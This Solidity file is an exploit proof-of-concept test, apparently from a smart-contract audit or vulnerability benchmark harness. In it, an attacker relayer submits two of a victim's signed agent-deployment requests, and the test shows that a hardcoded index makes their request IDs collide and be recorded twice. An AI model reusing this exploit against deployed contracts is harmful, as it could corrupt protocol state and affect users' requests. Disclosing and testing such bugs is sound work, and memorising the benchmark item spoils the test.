// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        bytes32 pid = keccak256("dup-project-l07");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        bytes memory sig1 = _sign(pk, pid, proposal, url1);
        bytes memory sig2 = _sign(pk, pid, proposal, url2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url1, sig1, 1);
        bytes32 req2 = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url2, sig2, 2);
        vm.stopPrank();

        assertEq(req1, req2, "hardcoded index should collide request IDs");
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 2, "duplicate request should be recorded");
        assertEq(ids[0], ids[1], "duplicate request IDs in deployment list");
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
